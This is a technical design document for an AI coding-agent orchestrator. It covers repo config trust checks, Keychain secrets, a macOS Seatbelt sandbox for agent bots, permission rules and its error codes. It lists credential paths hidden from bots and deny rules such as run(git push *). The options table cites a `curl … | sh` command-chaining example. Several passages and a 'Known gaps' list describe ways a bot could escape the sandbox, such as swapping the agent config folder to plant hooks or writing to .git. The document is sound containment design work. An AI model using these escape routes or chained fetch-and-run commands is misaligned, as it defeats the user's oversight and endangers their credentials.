- **A file tako can't read** keeps the repo untrusted. `repo_trust.set` refuses with its path.
- **Arms come back after the check.** When an arm comes back after a restart or after `arm.detach`, it starts after the trust check ends. So an arm in a trusted repo doesn't get `untrusted`.
- **Readers check trust first.** The gate reads `.tako/permissions.yaml` only from `trusted` folders (#27). [TDD 0007](0007-mcp.md#plan) step 2 does the same for servers, and `secrets::fill` waits for the server list too.
- **Always allow in a repo** keeps the repo trusted. In a `trusted` repo, `record_own_write` updates the record only when the file still matched it. In a repo with no config (`none`), tako's or any agent's, tako writes a first record that holds only the new file. In an `untrusted` or `changed` repo, tako refuses with `-32015` and writes nothing.

#### The arm's worktree

When an agent starts, or its CLI opens, tako also checks the agent's config in the arm's worktree. If it isn't what you trusted, tako asks you first. @andresousadotpt decided the rule, this plan, and its screens on 2026-12-22.

**Built:** the check when an arm starts or comes back, the prompt for an arm, and the check in `arm.attach`, with its line in `tako attach` and its state in **Open in terminal**. **Not built yet:** bot runs.

**What tako compares.** Only the paths in the `repo_config` of the agent that starts, read in the worktree. The same reader, the same `blake3` hashes, and the same rules for files that aren't plain as in the session folder. tako's own files stay out: tako never reads them from a worktree.

tako checks each file on its own. A file passes when its hash is one of these:

1. **Trusted in the repo now:** the hash in `trust.yaml`.
2. **Passed here last:** the hash that passed in this worktree at the last check, or that you trusted here.
3. **From git, and trusted before:** the file is still as git made it with the worktree, and you trusted that content at that path before.

A file that's gone passes when this worktree never had it, or when `trust.yaml` doesn't have it now. A file tako can't read never passes. If one file doesn't pass, tako asks.

| What differs from your folder                                           | What happens                                                                           |
| ----------------------------------------------------------------------- | -------------------------------------------------------------------------------------- |
| Nothing                                                                 | Passes                                                                                 |
| A file git ignores, like `settings.local.json`, isn't in the worktree   | Passes                                                                                 |
| Your folder has changes that aren't committed, and you trusted them     | Passes if you trusted the committed content before. If not, asks once for that content |
| The worktree started from another branch or an older commit             | The same                                                                               |
| You trusted a newer version in your folder after the worktree was made  | Passes: the worktree's file didn't change                                              |
| A merge or rebase brings in the version your folder has                 | Passes                                                                                 |
| A merge or rebase brings in another version                             | Asks                                                                                   |
| A file was added, changed, or removed in the worktree, by an arm or you | Asks, unless the new content is what your folder has and you trusted it                |
| A file went back to an older version you trusted once                   | Asks, unless it's the version your folder has now                                      |

**Data.** Two new files, which only `takod` writes. Both are outside every worktree.

| File                                                    | What it holds                                                                                                                                                                                 |
| ------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `~/.tako/sessions/<session>/trust/<repo ID>/<arm>.yaml` | One per worktree, named after the arm that made it. `files`: the hash of each file that passed. `new`: the hash of each file git put there that hasn't passed yet. Goes with the session      |
| `~/.tako/repos/<repo ID>/trusted-before.yaml`           | Per path, the last 20 hashes you trusted, in your folder or in a worktree. A copy of each goes in `trusted-before/<hash>`, for the diff. It starts with what `trust.yaml` and `trusted/` hold |

- **`new` is written when git makes the worktree,** before any agent starts in it. It covers the `repo_config` of every profile, so an agent that joins the worktree later has it too.
- **When a file passes,** its hash goes in `files` and leaves `new`. When a file that's gone passes, it leaves both. So going back to older content asks.
- **Arms that share a worktree** share its record.
- **Worktrees in two repos** each have their own record. A loop gives its worktrees the same name in every repo, so the repo ID is in the path. Trust in one repo never counts in another.
- **A worktree made before this is built** has no record. tako compares it with `trust.yaml` alone, so it may ask once.
- **An old record with no repo in its path,** `trust/<arm>.yaml`, never counts: tako can't tell which repo it belongs to ([#292](https://github.com/andresousadotpt/tako/issues/292)). It treats that worktree as one with no record. The old file goes with the session.

**When tako checks.** At one point: after the worktree is ready, and before the agent's process starts. Every way an arm starts goes through it:

| How the agent starts                                                         | Checks                                                                                                        |
| ---------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------- |
| `arm.start`, in a new worktree or with `worktree_of`                         | Before the process starts                                                                                     |
| **Start again**, or a prompt or an opened transcript that brings an arm back | The same                                                                                                      |
| An arm that comes back after a `takod` restart or `arm.detach`               | The same, after the session folder's own check                                                                |
| A saved agent session, with `session/load` or `session/resume`               | The same: `untrusted` goes on those calls too                                                                 |
| `tako attach` and **Open in terminal**, both through `arm.attach`            | Before `takod` locks the arm, and again after it closes the agent session, just before it returns the command |
| A bot run, once the bot runner exists                                        | The same point as an arm                                                                                      |

A process that tako starts in its own home, like an MCP server's sign-in, reads no worktree and needs no check. The check runs at each start: config that changes while an agent runs counts at the next one.

**Until you answer.** @andresousadotpt decided both on 2026-12-22:

- **The arm starts with the profile's `untrusted`,** as in a session folder you haven't trusted.
- **An agent with no `untrusted` doesn't start** until you trust the config, since it can't skip it. The arm gets `arm.failed` with `-32015`. The same goes for a session folder you haven't trusted. Both shipped profiles have the field.

`{folder}` stands for the worktree's real path too. Codex looks up trust by the folder first and by the repo after, so it finds the worktree. For Claude Code that also leaves out the project's `CLAUDE.md` and skills. `arm.attach` always refuses with `-32015`, and the arm stays in tako. If the second check refuses, the agent session is already closed, so `takod` unlocks the arm and the next prompt brings it back. Both checks look at the arm's repo first, then at its worktree. A worktree that's gone has no config, so there the CLI's own start fails.

If the arm's own repo isn't `trusted`, tako asks about the repo first, and the worktree's check waits for the next start. Another session folder that isn't `trusted` doesn't stop the check. `{folder}` stands for every session folder that isn't `trusted`, and for the worktree when it doesn't pass or its repo isn't `trusted`.

**Your answer.**

- **Trust** saves the hashes the prompt showed in the worktree's record, and adds them to `trusted-before.yaml`. It never writes `trust.yaml` or `trusted/`. So your folder still asks when the change gets there.
- **Not now** saves nothing. The next start asks again.
- **The same content in another new worktree** passes there through rule 3. In a worktree where an arm made the change, tako asks.
- **A file that changes while the prompt is open** gets `-32014`, and the prompt reloads.
- **An arm that already runs** keeps `untrusted` until it starts again, as in the session folder. A banner offers **Start again**. An arm that couldn't start gets **Trust and start**.
- **An arm that keeps its config** can still have a worktree that changed after it started. The arm goes on, but its CLI doesn't open. **Review** in **Open in terminal** opens the prompt, which says "writer's CLI doesn't open until you trust it." **Not now** leaves the arm as it is, with no banner.

**Interfaces.**

- `repo_trust.get`, `repo_trust.set`, and `repo_trust.get_file` take `arm` in place of `folder`, for that arm's worktree. An arm that isn't in an open session gets `-32004`.
- `repo_trust.asked` and `repo_trust.changed` get an `arm`, or `null` for a session folder. So does the `data` of `-32014` and `-32015`.
- Each arm in `session.get` and `session.changed` has a `config`: `on`, `off` until you answer, or `on_at_next_start` after you trust it.
- The diff compares with the hash that passed here last, then with the copy in `trusted/`. A file with neither shows as new.

**Speed.** The agent's own start isn't in the [speed budget](../adrs/README.md#speed-budget), and the check adds little to it. `session.open` doesn't change. Reading and hashing Claude Code's paths, release build, on one Mac on 2026-12-22, with files of 2 to 4 KB already in the file cache:

| Config files | Median | Slowest of 20 |
| ------------ | ------ | ------------- |
| 5            | 0.2 ms | 0.3 ms        |
| 100          | 4 ms   | 12 ms         |
| 1,000        | 34 ms  | 42 ms         |
| 9,000        | 302 ms | 348 ms        |

It runs on a blocking thread. Attach reads twice.

**What you see.**

| Screen                                                                 | What it shows                                                                                                                                                                               |
| ---------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [134](../../design/previews/repo-trust/134-trust-repo-config.png)      | The prompt for a repo, a long file, and the prompt after a file changed. The banner after **Not now**                                                                                       |
| [135](../../design/previews/repo-trust/135-trust-arm-config.png)       | The prompt for an arm's worktree: which arm, and a file that's new, changed, or gone. Several arms that wait: you answer one at a time. "config off" on an arm that runs without its config |
| [136](../../design/previews/repo-trust/136-arm-config-not-trusted.png) | An arm that can't start, with **Review**. **Open in terminal** and `tako attach` for an arm whose config isn't trusted                                                                      |

**@andresousadotpt approved four states with no drawing as built,** on 2026-12-23:

- The red box for an arm that can't start because its repo isn't trusted. The banner's **Review** stays too.
- The lines about links.
- The warnings for Keychain values and files over 1 MiB.
- The prompt for an arm whose CLI doesn't open.

**Tests.**

- **Unit:** every row of the table above. The record moves `new` to `files`. The history keeps 20. A worktree with no record. Two repos with the same worktree name.
- **Socket,** with the fake agent: a changed setting in the worktree gives `untrusted` on `session/new`, `session/load`, and `session/resume`, and not after **Trust** and a new start. The same after a `takod` restart and with `worktree_of`. `arm.attach` and `terminal.open` refuse, then open after **Trust**. The same when the worktree changes while the agent session closes. **Trust** for an arm leaves `trust.yaml` as it was. An old `digest` gets `-32014`.
- **UI:** each new screen, next to its mockup.

### Keychain values

`${keychain:name}` works only in files under the tako home ([ADR 0014](../adrs/0014-trust-sandbox.md#secrets)).

```rust
fn fill(value: &str, origin: &Path, home: &Path, store: &dyn SecretStore) -> Result<String, FillError>;
```

1. `origin` is the file the value came from. tako resolves its symlinks, and the home's. If the real path isn't inside the real home, or is inside `~/.tako/worktrees/`, any `${keychain:` in it fails with `FillError::RepoFile`. A symlink from `~/.tako/mcp.json` to a repo file doesn't pass, and neither does a file in an arm's worktree.
2. Each `${keychain:name}` is replaced, anywhere in the string: `"Bearer ${keychain:linear-token}"` works. `name` follows [TDD 0002's rule](0002-takod.md#methods-in-m1).
3. `takod` fills every string in a server entry, `command`, `args`, `env`, `url`, and `headers`, just before `session/new`, `session/load`, or `session/resume`. Never earlier.

| What fails             | What you see on the server's row                                                                           |
| ---------------------- | ---------------------------------------------------------------------------------------------------------- |
| A repo file            | "Repo files can't use Keychain values. Move this server to `~/.tako/mcp.json`." tako leaves the server out |
| No secret by that name | "The secret `linear-token` isn't set", with **Set**. tako leaves the server out                            |
| The Keychain refuses   | The Keychain's message. tako leaves the server out                                                         |

A filled value never reaches the log, the session file, or `arm.update`. Logs show `${keychain:name}`. Redaction removes Keychain values from transcripts ([ADR 0006](../adrs/0006-system.md)).

### Sandbox

Two layers ([ADR 0014](../adrs/0014-trust-sandbox.md#sandbox)). Layer 1, the agent's own sandbox, is the profile's `sandbox.on`, which TDD 0005's start plan already sends. Layer 2 is tako's, for bots only, and lives behind one interface:

```rust
pub trait Sandbox: Send + Sync {
    fn check(&self) -> SandboxState;
    fn wrap(&self, command: Command, policy: &SandboxPolicy) -> Result<Command, SandboxError>;
    fn failed_to_start(&self, stderr: &str) -> bool;
}

pub struct Command {
    pub program: PathBuf,
    pub args: Vec<String>,
    pub env: Vec<(String, OsString)>,
}

pub enum SandboxState {
    Ready,
    Missing(String),
}

pub struct SandboxPolicy {
    pub profile_file: PathBuf,
    pub writes: Vec<PathRule>,
    pub never_links: Vec<PathBuf>,
    pub protect: Vec<PathRule>,
    pub except: Vec<PathRule>,
    pub hidden: Vec<PathRule>,
    pub readable: Vec<PathBuf>,
    pub folders: Vec<PathBuf>,
    pub blocked_sockets: Vec<PathBuf>,
    pub outside: Outside,
    pub env: Vec<(String, String)>,
}

pub enum Outside {
    Open,
    Closed,
}

pub enum PathRule {
    Folder(PathBuf),
    Prefix(PathBuf),
    File(PathBuf),
}
```

- `wrap` takes the program, args, and env of TDD 0005's start plan, and returns new ones. `tako-platform` can't see `takod`'s `StartPlan`, so `bots::wrap` takes the plan apart and puts it back. It's the one place the runner wraps a bot's command ([TDD 0005](0005-agents.md#start-plan)).
- `failed_to_start` reads the agent's stderr for the backend's own start errors. The [fallback](#fallback) uses it.
- Backends: `Seatbelt` now. bubblewrap, and Endpoint Security if Apple removes `sandbox-exec`, later.
- **No I/O in the policy.** `bots::sandbox` builds it from the profile, the bot, and its folders, so a unit test checks it with no Mac.

**The policy for a bot:**

| Field             | Holds                                                                                                                                                                                                            |
| ----------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `writes`          | The worktree, the bot's temp, the `/dev` files from ADR 0014's profile, and `sandbox.bot.writes`. A path that ends in `*` is a `Prefix`                                                                          |
| `protect`         | Writes denied after `writes`: the profile's `sandbox.bot.protect.paths`, like agent settings, hooks, rules, and instructions, and each folder above them. See [Agent config](#agent-config)                      |
| `except`          | Writes allowed again after `protect`: the profile's `sandbox.bot.protect.except`, with `{worktree_dashed}` filled                                                                                                |
| `hidden`          | `~/.ssh`, `~/.aws`, `~/.config/gh`, `~/.config/glab-cli`, `~/Library/Application Support/glab-cli`, `~/.gnupg`, `~/.tako`, Cargo's logins (`~/.cargo/credentials.toml`), and your other terminals (`/dev/ttys*`) |
| `readable`        | Holes in `hidden`: the pinned adapter and the worktree                                                                                                                                                           |
| `folders`         | Every folder between `~/.tako` and each readable path, for metadata reads only. Node needs them                                                                                                                  |
| `blocked_sockets` | `takod`'s socket, `takod.sock` in `~/.tako` or `TAKO_HOME`                                                                                                                                                       |
| `outside`         | `Open`. `Closed` turns off the network, most macOS services, and signals to other processes. Only the [coding exercise](0023-practice.md#the-coding-exercise) uses it                                            |
| `env`             | `TMPDIR` set to the bot's temp, and `TMPPREFIX` to `zsh` inside it. Then `sandbox.bot.env` with `{tmp}` filled                                                                                                   |

Every path is a real path: `/private/var/…`, not `/var/…` ([ADR 0014](../adrs/0014-trust-sandbox.md#the-profile)). The backend finds the real path of `blocked_sockets` itself, so a linked `TAKO_HOME` can't open the socket. If it can't find the folder, the bot doesn't start.

**The bot's temp.** The arm's temp folder is `$TMPDIR/tako/arms/<arm>/` ([TDD 0005](0005-agents.md#start-plan)). The bot writes only to `tmp/` inside it. The profile file and any `deny` file sit next to `tmp/`, where the bot can read them but not change them.

#### Agent config

A bot must write some of its agent's files, but those files also hold config that runs later, outside the sandbox. `~/.claude.json` must stay writable, yet it holds Claude Code's user MCP servers. Memory files in `~/.claude/projects` are writable, and your own sessions load them. The profile's [`sandbox.bot.protect`](../adrs/0003-agents.md#sandbox) covers both, so tako's code names no agent's paths. Claude Code's:

```yaml
protect:
    paths:
        - ~/.claude/settings.json
        - ~/.claude/settings.local.json
        - ~/.claude/CLAUDE.md
        - ~/.claude/hooks
        - ~/.claude/rules
        - ~/.claude/agents
        - ~/.claude/commands
        - ~/.claude/skills
        - ~/.claude/plugins
        - ~/.claude/projects
        - ~/.claude/local
    except: ["~/.claude/projects/{worktree_dashed}"]
    watch:
        ~/.claude.json: [/mcpServers]
    scripts:
        ~/.claude/settings.json: &scripts
            - /statusLine/command
            - "/hooks/*/*/hooks/*/command"
            - /apiKeyHelper
            - /awsAuthRefresh
            - /awsCredentialExport
            - /otelHeadersHelper
        ~/.claude/settings.local.json: *scripts
```

| Field     | What tako does                                                                                                                                                                                                        |
| --------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `paths`   | Denies writes to them, after `writes`. A path that ends in `*` covers every path that starts with it                                                                                                                  |
| `except`  | Allows writes again, after `paths`. `{worktree_dashed}` is the worktree's real path with every character that isn't a letter or digit turned into `-`                                                                 |
| `watch`   | `takod` reads these JSON Pointers in each file before and after each bot run                                                                                                                                          |
| `scripts` | `takod` reads these JSON Pointers before each bot run. `*` matches every item. Each command that starts with a full path or a `~/` path is protected like `paths`, as its real path. Others are listed, not protected |

- **Memory.** With `except`, a bot writes agent memory only in its own project folder. Claude Code names that folder from the worktree path. Checked on 2026-12-19 against the folder names in `~/.claude/projects`: `/` and `.` both turn into `-`.
- **Agent folders stay in place.** `protect` also denies writes to each folder above a protected path, like `~/.claude`. Seatbelt checks only the two paths of a move, so without it a bot could move `~/.claude` away and put a new one, with its own hooks, in its place. Files in the folder stay writable.
- **Scripts.** The settings files are already in `paths`, so a bot can't change which scripts they name. `bots::scripts` reads them before the run, with I/O, and passes the paths to the policy. A command like `bash ~/x.sh` doesn't start with a path, so tako lists it with the file and pointer, never with the command text: a command can hold a secret.
- **After each run.** When a watched value changed, `takod` pauses the bot and shows you the diff. The bot doesn't run again until you've seen it. `takod` never writes the file back: tako doesn't write agent folders.

#### Seatbelt backend

1. **Render** ADR 0014's [profile](../adrs/0014-trust-sandbox.md#the-profile) from the policy, in its order: `(allow default)`, deny other apps, deny writes, allow `writes`, deny a link at each `never_links` path, deny `protect`, allow `except`, deny reads of `hidden`, allow `readable`, allow metadata of `folders`, deny connections to `blocked_sockets`.
2. **No path in the text.** Each path goes in as a parameter, `-D P0=/Users/…`, and the profile names `(param "P0")`. A `Prefix` becomes `(regex (string-append "^" (param "P3")))`, so `takod` escapes regex characters in that value: `.` becomes `\.`.
3. **Write** the profile to `sandbox.sb` in the arm's temp folder, mode `0600`.
4. **Wrap:** the program becomes `/usr/bin/sandbox-exec`, with `-f sandbox.sb`, the `-D` values, `--`, then the old program and its args. The start plan's env gets `policy.env`. The agent's own sandbox goes off with the profile's `sandbox.off`, since a sandbox can't start inside another.

**`check`** runs `/usr/bin/sandbox-exec -p "(version 1)(allow default)" /usr/bin/true` once when `takod` starts, on a blocking thread, with a 2-second limit. A missing file, a time-out, or a non-zero exit gives `Missing` with the reason. Settings › Agents shows it.

#### Fallback

| When                                                                                                                                                            | What tako does                                                                                                                      |
| --------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| `check` says `Missing`                                                                                                                                          | Start the bot with no wrap, its own sandbox on with `sandbox.on`, the policy's `env`, and your rules. It shows "Agent sandbox only" |
| The wrapped agent exits before `initialize` answers, and a stderr line starts with `sandbox-exec:`, like `sandbox-exec: sandbox_apply: Operation not permitted` | The same, once for this run. The log keeps the stderr                                                                               |
| It exits early for any other reason                                                                                                                             | The bot run fails, like an arm, with its last stderr lines. No fallback                                                             |
| One of the first two, and the profile has no `sandbox.on`: the agent has no sandbox of its own, like OpenCode                                                   | Don't start the bot. It shows "tako's sandbox isn't available, and OpenCode has none of its own"                                    |

A fallback only on these two signs means a broken profile can't quietly drop a bot to a weaker sandbox.

#### `use_own` bots

With `sandbox.bot.use_own: true`, like Codex, tako doesn't wrap the agent ([ADR 0014](../adrs/0014-trust-sandbox.md#codex-bots)). It keeps the agent's sandbox on, sets the bot's mode, and answers every request through the gate. The bot shows "Agent sandbox only".

The agent still gets the policy's `env`, so its `TMPDIR` is the bot's `tmp/`. Codex's `workspace-write` lets commands write to `TMPDIR` `[AI INFERRED]`. With your own `TMPDIR`, they could change the MCP servers' profile file next to `tmp/`.

The agent's sandbox covers only its commands, so its stdio MCP servers would run outside any sandbox. tako wraps each stdio server it sends instead: the server's command becomes `sandbox-exec` with a small profile. No reads of `hidden`, writes only to the bot's temp, no connection to `takod`'s socket, and the rest of the network open. The agent starts the server outside its own sandbox, so the two don't nest `[AI INFERRED]`. Servers from the agent's own config stay outside, and the bot shows that.

### Bot commits

A bot writes only to its worktree, so `git commit` fails in tako's sandbox: git writes to the repo's `.git`. Allowing `.git` would let a bot move any branch, like `main`, and plant files that run later outside the sandbox.

So `takod` commits for bots. The bot leaves its changes. When its run ends, `takod` commits them on the bot's `tako/<bot>/…` branch, outside the sandbox, with a message from the bot's report. Bots get the shipped deny rule `run(git commit *)`, so the agent is told no instead of failing. The sandbox profile stays as it is. The bots work builds the commit step. Whether arms in a session commit is a separate question for the sessions work.

### Interfaces

New JSON-RPC methods and notifications, named by [TDD 0002's rule](0002-takod.md#names):

| Name                     | Kind         | Params                                                                                      | Result or payload                                                                                                                                                                         |
| ------------------------ | ------------ | ------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `permission_rule.list`   | Request      | `session`, or none for global only                                                          | `rules`: each with `scope`, `list`, `rule`, `file`. `errors`: rules that don't parse                                                                                                      |
| `permission_rule.add`    | Request      | `scope` (`global`, `repo`, `bot`), `folder` (repo), `list` (`allow`, `ask`, `deny`), `rule` | `{}`                                                                                                                                                                                      |
| `permission_rule.remove` | Request      | The same                                                                                    | `{}`, or `-32004` if no such rule                                                                                                                                                         |
| `repo_trust.get`         | Request      | `folder` or `arm`                                                                           | `folder`, `arm`, `repo`, `state`, `digest`, `items`, and `changes`: a diff per file. Each has its first lines, `line_count`, `warnings`, and the shown names of the `agents` that load it |
| `repo_trust.get_file`    | Request      | `folder` or `arm`, `path`, `digest`                                                         | `runs`: every line of the file or its diff. An old `digest` gets `-32014`                                                                                                                 |
| `repo_trust.set`         | Request      | `folder` or `arm`, `digest`                                                                 | `{}`                                                                                                                                                                                      |
| `repo_trust.asked`       | Notification |                                                                                             | `folder`, `arm`, `repo`, `state`                                                                                                                                                          |
| `repo_trust.changed`     | Notification |                                                                                             | `folder`, `arm`, `repo`, `state`                                                                                                                                                          |
| `sandbox.check`          | Request      | none                                                                                        | `state`: `ready` or `missing`, `reason`                                                                                                                                                   |

- `permission_rule` is the glossary's "Permission rule". `permission.*` from TDD 0005 stays the name for one open request.
- **Not now** calls nothing. It only closes the prompt.
- `folder` is the session folder that holds `.tako/permissions.yaml`. With `scope: bot`, `bot` names the bot. `list` takes `drop` too, only with `scope: global`.
- Each item in `errors` holds the `scope`, `list`, `rule`, `file`, `line`, and `message`.

New error codes, after TDD 0005's:

| Code     | Name          | When                                                                                                                                                                                            | `data`                    |
| -------- | ------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------- |
| `-32013` | Bad rule      | `permission_rule.add` with a rule that doesn't parse                                                                                                                                            | `rule`, `message`         |
| `-32014` | Trust changed | `repo_trust.set` or `repo_trust.get_file` with a `digest` that no longer matches the files                                                                                                      | `folder`, `arm`, `digest` |
| `-32015` | Not trusted   | `permission_rule.add` with `scope: repo`, a repo write by `mcp_server.add` or `remove`, or `arm.attach`, on an `untrusted` or `changed` repo. In `arm.failed`, for an agent with no `untrusted` | `folder`, `arm`           |

### Flow: a session prompt, answered from rules

1. The Writer arm, in Accept edits, asks to run `CI=1 npm test && git push`.
2. The gate reads `rawInput.command` through the profile's `requests`, and splits it: `npm test`, `git push`.
3. `git push` matches the shipped deny rule `run(git push *)`. The gate answers `reject_once`. You see no prompt. The tool call shows as refused, with the rule.
4. The arm runs `npm test` alone. `run(npm test *)` allows it. The gate answers `allow_once`.
5. The arm asks to run `cargo fmt`. No rule covers it, so the gate returns `Ask`, and `permission.asked` goes to the app.
6. You pick **Always allow**, keep `cargo fmt *`, and pick **Repo**. The rule lands in `.tako/permissions.yaml`, the trust record follows it, and the agent gets `allow_once`.

### Errors

| What fails                                                        | What you see                                                                                                                          |
| ----------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------- |
| A rule doesn't parse                                              | Settings › Agents and `tako check`: the file, line, and rule. A broken deny rule: "tako asks before every `run` until you fix this"   |
| `settings.yaml` doesn't parse on **Always allow**                 | "Fix settings.yaml first", from the settings store. The agent gets nothing until you answer again                                     |
| The trust check can't read a file                                 | The prompt lists the path and the error. The repo stays untrusted                                                                     |
| The files change while the prompt is open                         | The prompt reloads and names the files that changed                                                                                   |
| A Keychain value in a repo file                                   | The server row: "Repo files can't use Keychain values"                                                                                |
| `sandbox-exec` is missing or fails to start                       | The bot's chip: "Agent sandbox only", with the reason                                                                                 |
| The same, and the agent has no sandbox of its own                 | The bot doesn't start: "tako's sandbox isn't available, and OpenCode has none of its own"                                             |
| A watched agent file changed in a bot run                         | The bot pauses. Its report shows the diff                                                                                             |
| A profile has no `deny` field                                     | The mode picker: "No deny rules reach Codex in Auto review"                                                                           |
| An agent with no `untrusted` starts on config you haven't trusted | The arm: "writer can't start. Acme Agent can't skip the config in writer's worktree, and it isn't what you trusted.", with **Review** |
| A `repo_config` path leaves the repo                              | The profile is broken: "repo_config takes paths inside the repo, like .claude/settings.json"                                          |

## Options

| Option                                                                       | Verdict                                                                                                                             |
| ---------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| **Split shell commands, and give up to "not covered" on what's unclear**     | **Chosen.** A prefix match on the whole line lets `npm test && curl … \| sh` through. Same rules as Claude Code                     |
| Match `run` rules on the whole command line                                  | No: one allowed prefix allows anything after `&&`                                                                                   |
| A full shell parser crate                                                    | No: a bigger attack surface, and it still can't know what `eval` or `xargs` runs `[AI INFERRED]`                                    |
| **A `requests` field in the profile, with JSON Pointers**                    | **Chosen.** Reads any agent's `rawInput` with no agent names in code. A new agent is a profile line                                 |
| Read `title` as the command                                                  | No: Codex's title is a summary, not the command. A title is for people                                                              |
| Only ACP's own fields                                                        | No: `run`, `fetch`, and `mcp` rules would never match. `run(npm test *)` would still ask                                            |
| **tako's own buttons on a prompt. The agent gets `allow_once`**              | **Chosen.** ADR 0013: "always" lives in tako, so it holds on every agent                                                            |
| Pass the agent's `allow_always`                                              | No: the rule would live in the agent, out of tako's list                                                                            |
| **Deny rules passed in every mode**                                          | **Chosen.** Covers what the agent doesn't ask about, like Claude Code's reads in its working folders, and a mode change mid-session |
| Deny rules passed only in Auto review and Full access                        | No: `read(.env)` never reaches the gate in Ask, and a switch to those modes starts the agent again                                  |
| **Shipped deny rules as their own scope, plus `permissions.drop`**           | **Chosen.** A new `permissions` key in your file can't drop them by accident. Only the global file can turn one off                 |
| Write them into `settings.yaml` at first run                                 | No: tako never writes a full settings file ([TDD 0003](0003-storage.md#first-run)), and a new shipped rule wouldn't reach you       |
| **A profile field, `untrusted`, sent only in an untrusted repo**             | **Chosen.** The agent doesn't trust a repo tako doesn't trust. Your own settings still load                                         |
| The profile's `isolate` in an untrusted repo                                 | No: it also drops your own settings, like Claude Code's `settingSources: []`                                                        |
| **Each profile's `repo_config` in the trust set**                            | **Chosen.** A repo with only `.claude/settings.json` gets a prompt, and you can trust it. A repo with no config at all needs none   |
| Trust only tako's files                                                      | No: a repo with only agent config is never asked about, yet always gets `untrusted`, and you can never trust it                     |
| Instruction files, like `CLAUDE.md`, in `repo_config`                        | No: the agent reads them as guidance. They don't run code, and they change often                                                    |
| **A copy of each trusted file, for the diff**                                | **Chosen.** A real line diff, even for files git doesn't track. The files are small                                                 |
| Hashes only                                                                  | No: tako could say what changed, not how                                                                                            |
| The diff from git, at the commit you trusted                                 | No: misses changes that aren't committed, and a branch switch confuses it                                                           |
| **Check the worktree at each start, file by file, against what you trusted** | **Chosen.** It asks only about content you never saw at that path, or that changed in the worktree                                  |
| Compare the worktree's whole digest with `trust.yaml`                        | No: every ignored file, uncommitted change, or older branch would ask                                                               |
| Pass any content you ever trusted                                            | No: a file could go back to a version you replaced, and tako wouldn't ask                                                           |
| Ask git which files the arm changed                                          | No: git doesn't list ignored files the same way, and a commit or merge in the worktree changes the answer                           |
| Copy your folder's trusted config into the worktree                          | No: it changes files in the arm's branch, and they end up in its diff                                                               |
| **Start with `untrusted` until you answer**                                  | **Chosen.** The same as in the session folder. The arm works while you're away                                                      |
| Wait until you answer                                                        | No: an arm you left alone would stop, and it needs a new arm state                                                                  |
| **Don't start an agent with no `untrusted` until you trust the config**      | **Chosen.** It can't skip the config, so tako asks first                                                                            |
| Start it with a warning                                                      | No: tako asks before an arm uses config you haven't trusted                                                                         |
| **Fall back on two clear signs only**                                        | **Chosen.** A broken profile fails loudly instead of running with less                                                              |
| Fall back on any early exit                                                  | No: a bug in tako's profile would quietly drop every bot to the agent's sandbox                                                     |
| **Refuse a bot whose agent has no sandbox, when tako's is missing**          | **Chosen.** ADR 0014 promises a sandbox for every bot                                                                               |
| Run it with your rules only, and show "No sandbox"                           | No: the bot would run with no sandbox at all                                                                                        |
| **Warn that host rules hold only for the web tool. A proxy later**           | **Chosen** for now. No new code. The proxy needs its own ADR, then a spike on both shipped agents                                   |
| A local HTTP and SOCKS proxy per bot now, like Claude Code's                 | Not yet: a proxy in `takod`, and agents whose runtime ignores `HTTPS_PROXY` break                                                   |
| An allow list of IP addresses                                                | No: hosts change their addresses, and a CDN shares one with many hosts                                                              |
| **`sandbox.bot.protect`, and a check of watched keys after each run**        | **Chosen.** The list lives in the profile, not in code. A new MCP server in `~/.claude.json` pauses the bot                         |
| A config folder per bot, like `CLAUDE_CONFIG_DIR`                            | No: the agent would likely sign in again, per bot, which breaks bot logins `[AI INFERRED]`                                          |
| **`takod` commits for bots**                                                 | **Chosen.** The smallest hole, and it matches "Only `takod` pushes"                                                                 |
| Allow the repo's `.git`, except `hooks/` and `config`                        | No: fragile. git writes many paths, like `packed-refs` and logs, and a bot could move any branch                                    |
| A separate clone per bot, with `git clone --shared`                          | No: changes TDD 0005's worktrees for bots                                                                                           |
| **Wrap each stdio MCP server tako sends to a `use_own` bot**                 | **Chosen.** A Codex bot's servers can't read `~/.ssh`                                                                               |
| Accept that they run outside any sandbox                                     | No: they can read your keys, and likely reach the network `[AI INFERRED]`                                                           |
| Run Codex bots in tako's sandbox in `agent-full-access`                      | No: the spike showed no rule holds there                                                                                            |
| **Paths as `-D` parameters**                                                 | **Chosen.** A path with `"` or `)` can't change the profile                                                                         |
| Paths written into the profile text                                          | No: needs escaping for Seatbelt's syntax. One mistake opens a hole                                                                  |

## Checks

- **Speed:**
    - The gate compiles rules once per arm and per change. One decision is a few `GlobSet` and word-tree lookups: well under 1 ms `[AI INFERRED]`. The unit tests time it with 500 rules.
    - Trust hashing runs after `session.open` returns, on a blocking thread, so the 100 ms target holds. Config files are small.
    - `check` runs `sandbox-exec` once per `takod` start, not per bot.
- **Security and privacy:**
    - **Fail closed.** An unknown request, a command the splitter gives up on, a broken deny rule, and an untrusted repo all lead to asking or refusing, never to allowing.
    - **Deny holds across scopes.** No repo, bot, or arm rule can lift a shipped or global deny rule. Only `permissions.drop` in your global file can turn a shipped rule off.
    - **Secrets.** Filled values exist only in memory and in `session/new`. A repo file can't name a Keychain item.
    - **Trust is per byte.** Any change, even a space, asks again. The digest in `repo_trust.set` stops a change slipped in while the prompt is open.
    - **Sandbox files.** The profile and `deny` files sit where the bot can't write. Paths go in as parameters.
    - **What leaves your Mac:** nothing new.
    - **Known gaps:** host rules in tako's sandbox hold only for the agent's web tool, until the proxy. Servers from Codex's own config run outside any sandbox. Agent files a profile doesn't list in `protect` or `watch` stay writable, and so do scripts a command reaches only through another program, like `bash ~/x.sh`. A script inside an `except` folder stays writable too.
- **Tests,** at the levels in [TDD 0004](0004-tests.md#levels):
